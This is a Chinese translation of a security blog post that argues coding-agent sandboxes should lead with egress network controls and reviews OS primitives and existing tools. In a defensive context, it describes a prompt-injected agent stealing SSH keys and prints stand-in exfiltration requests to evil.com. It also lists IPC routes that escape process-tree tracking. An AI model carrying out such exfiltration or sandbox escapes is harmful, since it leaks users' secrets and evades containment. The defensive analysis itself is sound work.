---
title: "所有人的 Agent 沙箱思路都做反了：为什么应该网络策略优先"
date: 2026-12-26 23:35:00
categories:
  - 翻译
tags:
  - "中文翻译"
  - "AI"
  - "Agent"
  - "Sandbox"
  - "网络安全"
  - "macOS"
author: "contra (@contrahacks)"
source_name: "contra.io"
original_url: https://contra.io/blog/agent-sandboxing-network-first/
original_title: "Everyone Is Sandboxing Agents Backwards"
cover: /uploads/contra-agent-sandboxing-network-first/egress-pipeline.png
audio: /uploads/contra-agent-sandboxing-network-first/audio.mp3
audio_mode: podcast
audio_duration: "07:38"
---

> 中文翻译｜原作者：contra（[@contrahacks](https://x.com/contrahacks/status/2135909406386860464)）｜原文：<https://contra.io/blog/agent-sandboxing-network-first/>（2026-12-23）｜文中 3 张架构图均已原地汉化。

2026 年 12 月 23 日 · 阅读约 10 分钟

文件系统沙箱总会漏，在 macOS 上尤甚。应当优先通过 L4 白名单、L7 检查与网络画像切断数据外泄路径。

- [安全](https://contra.io/blog/?tag=security)
- [macOS](https://contra.io/blog/?tag=macos)
- [智能体](https://contra.io/blog/?tag=agents)
- [网络](https://contra.io/blog/?tag=networking)

看看目前各类编程智能体运行框架是如何做安全封锁的，几乎所有人都在反着解决问题。

一个被劫持或遭受提示词注入的会话，要酿成真正的数据泄露，必须完成两件事：读取你磁盘上的机密信息，再把它们传出本机。

## 为什么文件系统优先的沙箱是西西弗斯式的苦役

试图封死磁盘上的每一个敏感字节，无异于永无止境地推石上山。编程智能体需要编译器、语言服务器和 git 二进制程序，这些工具会触及你大半个主目录，通过临时文件夹、缓存、符号链接、本地套接字和继承的环境变量留下数不清的侧门。

在 macOS 上，照搬 Linux 思路的路径白名单漏得更快。macOS 进程通过 Mach IPC、XPC、LaunchServices、Keychain 辅助进程、分布式通知以及剪贴板进行通信，它们没有一个长得像 `/Users` 下的 POSIX 文件树。保留文件系统沙箱，是为了防止出问题的命令清空你的主目录，但别再把机密安全押注在“禁止读取”上了。

![示意图：遭受提示词注入的智能体将本地文件系统泄露的数据送入三层出站网络策略关卡（L4 白名单、L7 动词/路径/载荷检查与行为画像），拦截 evil.com 与恶意 POST 请求，同时放行限定范围内的正常工作流量。](/uploads/contra-agent-sandboxing-network-first/egress-pipeline.png)

*当出站外泄在 L4、L7 与行为层被拦截后，本地读取泄露也就失去了实际收益。*

## 把主防线筑在网络策略上

如果你的智能体因读取了被投毒的 GitHub Issue 而遭到提示词注入，并拿到了 SSH 密钥，只要掐断它的出站流量，这次劫持就会变成一条死胡同。只要智能体无法向外回连，攻击者就什么也偷不走。

### 第 1 层：默认拒绝的 L4 与代理接管的 DNS

只放行当前任务所需的主机名（模型推理服务、Git 代码托管平台、包仓库以及本地回环开发服务器），并在策略代理内部终结 DNS 解析，使裸 IP 直连和 DNS 隧道在建立连接前就告失败。一旦未知主机在传输层被直接丢弃，`curl https://evil.com` 就会当场碰壁。

### 第 2 层：L7 动词、路径限定与本地分类器

面对 github.com 或 s3.amazonaws.com 这类多租户域名，单靠主机名白名单依然会失效——被劫持的智能体可以把机密发送到同一主机下的公开 Gist 或攻击者控制的存储桶中。L7 策略能够补上这一缺口：

- **HTTP 动词规则：** 将读操作（GET、HEAD）与写操作（POST、PUT、DELETE）分离。
- **路径范围限定：** 允许更新 Pull Request，同时拦截对 `/gists`、第三方仓库或 Webhook 的写入。
- **出站 DLP 扫描：** 在字节流发出前，扫描请求头、查询参数和请求体中的密钥块与令牌前缀。
- **入站提示词注入扫描：** 运行框架内置的小型端侧分类器可以在本地以低延迟对抓取的网页和 Issue 讨论串进行打分，在注入内容进入上下文之前将其捕获。

### 第 3 层：凭据替换

更进一步的做法是让原始机密彻底远离智能体。机密注册表只向运行时发放一个虚拟占位符，唯有当请求精确匹配该机密所允许的主机与路径时，出站代理才会将真实令牌替换进去。即便环境变量被完整导出，也不会泄露任何有用的信息。

![示意图：第 3 层凭据替换——智能体运行时仅持有虚拟令牌 sk-dummy-9f2a，真实机密保留在机密注册表中；出站代理仅对 api.anthropic.com 等获批主机注入真实密钥，并拒绝为恶意主机执行替换。](/uploads/contra-agent-sandboxing-network-first/cred-swap.png)

*凭据替换将真实机密隔离在运行时之外：恶意目标最多只能收到一个毫无用处的虚拟令牌。*

## 行为画像与 MCP 声明

面对五花八门的代码仓库，静态 YAML 白名单很快就会捉襟见肘，诱使工程师放开通配符规则甚至直接关掉沙箱。更好的做法是为每个工作区的正常网络行为建立画像（访问的主机、HTTP 动词、路径以及典型载荷大小），放行基线流量，并暂停异常请求以待人工审批：

- 首次连接从未见过的域名。
- 对此前仅使用过 GET 访问的主机发起 POST 或 PUT 请求。
- 在读取不可信输入后，紧接着出现载荷体积骤增或高熵机密字符串。

运行框架还可以让 MCP 服务器和技能在安装时声明它们预期访问的主机名。一旦你批准了某个扩展，它声明的域名就会自动加入工作区基线，从而让预期之外的出站流量一目了然。

试着切换下方的各个防御层，看看不同攻击分别会被哪一层拦截，以及单一防御层会在哪里漏防：

交互式出站流量模拟器

切换防御层并测试真实的智能体流量

L4 白名单 · L7 动词、路径与分类器 · 第 3 层凭据替换 · 行为画像 · curl evil.com · POST /gists · GET /issues（注入） · POST api.anthropic.com · 向 Webhook 泄露令牌 · 对仓库首次执行 PUT · `POST https://evil.com/drop` · 已在 L4 拦截

智能体读取本地 SSH 密钥，并尝试将 base64 字节发送到 evil.com。

1. L4 白名单：拦截

在建立连接前丢弃未知主机名与裸 IP。

2. L7 检查：空闲

检查 HTTP 动词、URI 路径、DLP 以及入站文本。

3. 行为画像：空闲

标记超出基线的域名、请求方法或载荷大小。

4. 凭据替换：开启

仅在匹配规则时将虚拟占位符替换为真实密钥。

## 为什么网络沙箱与流量引导如此困难

所有人都把网络隔离留到最后才做，因为尽管它的回报最大，啃起来却最难。文件系统牢笼很容易交付；但要把智能体及其子工具发出的每一个数据包都透明地强制导入本地代理、且不允许任何绕过，做起来极其残酷。

设置 HTTP_PROXY 和 HTTPS_PROXY 充其量只是一种提示：静态编译的二进制程序、自定义 DNS 客户端以及被劫持的脚本随时可以无视环境变量。以下是各大操作系统目前的现状：

| 操作系统 | 本地沙箱原语 | 强制流量引导 | 阻碍本地工具的因素 |
| --- | --- | --- | --- |
| **macOS** | Seatbelt（`sandbox-exec`）、[Endpoint Security 库](https://developer.apple.com/documentation/endpointsecurity/es_new_client(_:_:))、`NETransparentProxyProvider` | 需要经公证的系统扩展 + Apple 专门签发的权限 | 强化运行时会阻止 `DYLD_INSERT_LIBRARIES` 动态库插桩；无 eBPF |
| **Linux** | Landlock、seccomp-bpf、用户与网络命名空间 | 内核 eBPF（托管 Pod / CNI）或在允许时使用无 root 命名空间 | Landlock 仅检查 TCP/UDP 端口（不支持主机名或载荷）；Pod 通常禁用用户命名空间 |
| **Windows** | AppContainer、作业对象、Windows 过滤平台（WFP） | 需要经过签名的内核态 WFP 标注驱动（或使用 Hyper-V / WSL2 虚拟机） | AppContainer 仅能开关粗粒度能力（`internetClient`）；Win32 工具常与严格的 ACL 冲突 |

在 **macOS** 上，干净利落的流量检查与引导被拆分在两部分能力之间：一是经公证的 `NETransparentProxyProvider` 系统扩展（像 Little Snitch 一样需要在“系统设置”中手动批准），二是由 Apple 人工审核的 Endpoint Security 权限。虽然可以用 `sandbox-exec` 丢弃非 localhost 套接字，但启用了强化运行时的二进制程序由于无法自行将流量引导至 localhost，依然会运行失败。

在 **Linux** 上，Landlock 的能力止步于原始 TCP/UDP 端口号（不识别主机名或字节内容）。宿主机级 eBPF CNI 流量引导在托管 Kubernetes 集群中效果很好，但它依赖宿主机特权能力（`CAP_BPF` 和 `CAP_NET_ADMIN`），而本地开发工具和无特权智能体 Pod 并不具备这些权限。在 **Windows** 上，AppContainer 和作业对象能够很好地隔离文件与进程，但透明连接重定向仍然离不开内核态 WFP 标注驱动。

### “大不了我拒绝使用 macOS”

避开 macOS 并不能绕过问题：任何交付 iOS、watchOS 或 Mac 软件的团队，最终都需要让智能体在 macOS 硬件上运行 Xcode 构建和模拟器，更不用说大多数开发者本来就在 Mac 上写代码。安全隔离必须同时覆盖 macOS、Linux 和 Windows。

## 为什么进程树追踪会失效

就算代理已经就绪，想要引导智能体“整个进程树”的流量依然会失败，因为桌面操作系统经常通过 IPC 把子任务转交给位于你 PID 层级之外的常驻宿主机守护进程：

![示意图：直接派生的子编译器留在受追踪的 PID 树内，而 macOS 的 launchd 与 XPC、Linux 的 systemd 与 D-Bus，以及 Windows 的 COM 与 WinRT 代理均在受追踪进程树之外的宿主机侧执行，从而绕过基于 PID 的出站规则。](/uploads/contra-agent-sandboxing-network-first/process-escapes.png)

*每当 IPC 调用唤醒运行在进程树之外的宿主机守护进程时，针对智能体 PID 树的追踪就会失效。*

- **macOS：** `launchd`（launchctl、LaunchAgents、SMAppService）、LaunchServices（`open`、NSWorkspace）、XPC/Mach 服务、CoreSimulator（`simctl`）、AppleEvents（`osascript`、快捷指令）、双重 fork 以及宿主机套接字（如 Docker Desktop），全都挂载在 PID 1 下运行于调用方 PID 树之外。
- **Linux：** 双重 fork 会将父进程重新挂载到 PID 1 或最近的子进程收割者（可通过 cgroups v2 slice 修复），但 `systemd --user`、D-Bus 激活、cron/at 以及宿主机 Unix 套接字依然能干脆利落地跳入外部守护进程层级。
- **Windows：** 禁用脱离机制的作业对象可以可靠地约束直接子进程，但 COM/DCOM 激活、WinRT 代理、Windows 服务以及任务计划程序仍然在宿主机代理令牌和防火墙规则下执行。

## 目前行之有效的方案：nono.sh、gVisor、microVM 与 Cilium

| 方案 | 支持本地运行（macOS/Win）？ | 强制流量引导 | L7 与载荷检查 | 主要短板 |
| --- | --- | --- | --- | --- |
| **nono.sh** | 是（Seatbelt / Landlock） | 否（搁置未做） | 端点 + 凭据替换（无载荷检查） | 缺乏流量引导时，二进制程序直连被封禁套接字会报错失败 |
| **gVisor** | 仅限 Linux Pod / 虚拟机 | 是（`Netstack`） | 否（需配合宿主机外代理） | 重度构建与 git 操作存在系统调用开销 |
| **microVM** | Linux KVM；在 macOS/Win 上较重 | 是（vNIC / `vsock`） | 否（需配合宿主机外代理） | macOS 缺乏原生 KVM，且限制最多同时运行 2 个 macOS 客户机 |
| **Cilium** | Linux 集群 | 是（eBPF CNI） | 原生支持 L4；L7 委托给 Envoy | 将 HTTP 解析委托给内存不安全的 C++ Envoy |

**nono.sh：** [nono.sh](https://nono.sh/) 是目前最犀利的开源沙箱。单个无特权 Rust 二进制程序即可采用故障关闭的默认策略收紧 macOS Seatbelt 和 Linux Landlock，同时由 [nono-proxy](https://nono.sh/network-filtering) 拦截元数据 IP、执行 L7 端点动词/路径规则，并在出站时注入 API 密钥。不过它仍留有两处缺口：一是在 macOS 和 Linux 上都搁置了流量引导（因此无视代理环境变量的二进制程序会直接崩溃报错），二是缺少载荷 DLP 与提示词注入扫描。

**gVisor：** [gVisor](https://gvisor.dev/) 通过将每一次系统调用路由至其 Go 语言实现的应用内核（**Sentry** + Systrap + DirectFS）和虚拟 TCP/IP 协议栈（**Netstack**），在托管 Linux 环境中同时解决了流量引导和 PID 树逃逸问题。沙箱内的任何进程都无法绕过网络引导，也无法派生到宿主机 D-Bus 上；代价是在系统调用密集的构建任务中存在明显的耗时开销，且仅支持 Linux，同时 Netstack 止步于 L3/L4 隔离。

**microVM：** 硬件虚拟化借助一次性根文件系统（rootfs）和虚拟网卡，将磁盘与进程树干脆利落地封装起来。在 Linux 上，**KVM + Firecracker** 能在约 125 ms 内启动精简客户机，内存开销低于 5 MiB（`libkrun` 则在 Linux KVM 与 macOS `Hypervisor.framework` 之间架起了桥梁）。在 macOS（`Virtualization.framework`）上运行 Linux microVM 体验良好，但原生 macOS Xcode 客户机只能退回厚重的完整虚拟机，且受限于 Apple 最多同时运行两个客户机的上限；Windows 的 **Hyper-V / WSL2** 能干净地隔离 Linux，但启动开销更高。如果 macOS 能提供一等公民级别的 KVM 级 microVM，这一差距将大幅缩小；然而即便在虚拟机内部，你依然需要在虚拟网卡外围套一层外部 L4/L7 代理。

**宿主机外中间人代理与内存安全代理缺口：** 在如今的生产集群中，策略执行通常位于宿主机之外，常见做法是用 **Cilium** 包裹 Pod 或虚拟机。Cilium 的 eBPF 数据路径仅工作在 L4，而把 L7 HTTP 规则委托给 **Envoy**。这就留下了一道巨大的缺口：Envoy、Nginx 和 HAProxy 都是内存不安全的 C 与 C++ 代码库，却偏偏部署在直面不可信数据的解析边界上。智能体安全迫切需要一个专用的、内存安全的 **L7 出站代理**，覆盖约 40 种开发者常用协议（DNS、HTTP/1-3、WebSockets、gRPC、Postgres、MySQL、Redis、SSH、FTP 等）——这些大多是逻辑直接的协议管道工程，只待有人动手写出。

## 更好的操作系统原语与当下如何部署

操作系统层面的能力同样有改进空间：Linux **Landlock** 在内核中加入更丰富的网络策略而无需回调用户态，Apple 开放干净的本地流量引导原语而不再要求专门审批的安全权限，Windows 则为每个 AppContainer 暴露无需特权的代理重定向接口，省去自定义签名 WFP 驱动的麻烦。

*纵深防御能将本地爆炸半径控制在最小范围，而网络出站策略则彻底抹除了攻击者的收益。*

1. **默认拒绝出站 L4 流量**，配合显式主机名白名单与代理管控的 DNS。
2. **叠加 L7 规则与本地分类器**，限定 HTTP 动词与路径范围，并标记入站提示词注入或出站 DLP 泄露。
3. **在代理层替换凭据**，借助机密注册表，用虚拟令牌抵御运行时转储泄露。
4. **叠加行为画像层**（以 MCP 和技能的主机声明作为初始基线），放行正常流量并对异常请求提示确认。
5. **在底层保留文件系统沙箱**，保障磁盘完整性，但不再把机密安全押注在“禁止读取”上。

彻底断绝通往 evil.com 的网络连接，会从根本上改写攻击智能体的经济账。锁好磁盘，防止智能体毁掉你的机器；然后把真正的强制防线，筑在失窃数据试图离开的地方。

作者：Eric Schoffstall

[全部文章](https://contra.io/blog/) [首页](https://contra.io/) [RSS](https://contra.io/blog/rss.xml)
